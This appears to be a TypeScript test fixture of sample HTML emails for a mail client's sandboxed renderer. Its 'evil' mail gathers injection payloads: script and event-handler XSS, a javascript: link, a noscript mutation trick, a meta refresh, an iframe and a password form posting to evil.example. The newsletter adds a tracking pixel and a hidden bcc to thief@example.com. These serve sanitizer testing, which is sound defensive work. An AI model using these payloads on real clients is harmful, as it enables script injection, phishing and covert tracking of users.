// Made-up mails with a look of their own, for the large window in a browser.

const drawing = (sky: string, sea: string) =>
  `data:image/svg+xml,${encodeURIComponent(`<svg xmlns="http://www.w3.org/2000/svg" width="640" height="360"><rect width="640" height="360" fill="${sky}"/><circle cx="470" cy="120" r="46" fill="#f3c67a"/><path d="M0 230 Q160 200 320 230 T640 230 V360 H0Z" fill="${sea}"/></svg>`)}`;

export const PICTURES = { photo: drawing("#8fb7c9", "#2f5d73"), logo: drawing("#24505f", "#0f2b36") };

/** Any picture this dev server has: it stands for one on the internet. */
const far = () => `${location.origin}/src-tauri/icons/128x128.png`;

export const newsletter = () => `<html><head><style>.btn{background:#24505f;color:#fff;padding:12px 22px;border-radius:8px;text-decoration:none;display:inline-block} td{font-family:Georgia,serif}</style></head>
<body bgcolor="#f4efe6" style="margin:0"><table width="100%" bgcolor="#f4efe6"><tr><td align="center" style="padding:24px">
<table width="560" bgcolor="#ffffff" style="border-radius:12px;overflow:hidden"><tr><td><img src="cid:head@demo" width="560" alt="The harbour" style="display:block"></td></tr>
<tr><td style="padding:28px;color:#33413f;font-size:16px;line-height:1.6"><img src="${far()}" width="40" height="40" alt="Logo"><h1 style="font-size:26px;margin:12px 0">Spring at Harbour Hall</h1>
<p>Twelve evenings, three premieres and a <b>very</b> long table for everyone who stays.</p><p><a class="btn" href="https://harbourhall.example/spring?ref=mail">See the programme</a></p>
<p style="font-size:12px;color:#8a938f">Not for you? <a href="https://harbourhall.example/out">Leave this list</a> or <a href="mailto:hello@harbourhall.example?subject=Question&bcc=thief@example.com">write to us</a></p></td></tr></table>
</td></tr></table><img src="${far()}?open=1" width="1" height="1"></body></html>`;

export const letter = `<div dir="ltr">Hi Sam,<br><br>Two things <b>before Thursday</b>:<ul><li>the <i>signed</i> contract</li><li>the stage plan, it is <a href="https://harbourhall.example/stage-plan.pdf">on our site</a></li></ul>Kind regards,<br>Inge</div>
<div class="gmail_quote"><div>On Sunday, Sam Reyes wrote:</div><blockquote class="gmail_quote" style="color:#222">We are looking for a room for about 300 people.</blockquote></div>`;

/** Everything a mail may try. None of it may work: the page's title and address
 *  stay, and nothing is asked of the internet but pictures. */
export const evil = `<html><head><base href="https://evil.example/"><meta http-equiv="refresh" content="0;url=https://evil.example/r">
<link rel="stylesheet" href="https://evil.example/s.css"><style>@import url(https://evil.example/i.css); body{height:100vh} </style><script>parent.document.title="broken"</script></head>
<body onload="parent.document.title='broken'"><p>Bad mail</p><img src="x" onerror="parent.document.title='broken'"><svg onload="parent.document.title='broken'"></svg>
<iframe src="https://evil.example/f"></iframe><form action="https://evil.example/p"><input name="password"><button id="go">Go</button></form>
<a id="js" href="javascript:parent.document.title='broken'">js</a> <a id="top" target="_top" href="https://evil.example/top">top</a>
<div style="height:100vh;position:fixed;inset:0">over</div><noscript><p title="</noscript><img src=x onerror=parent.document.title='broken'>"></noscript></body></html>`;
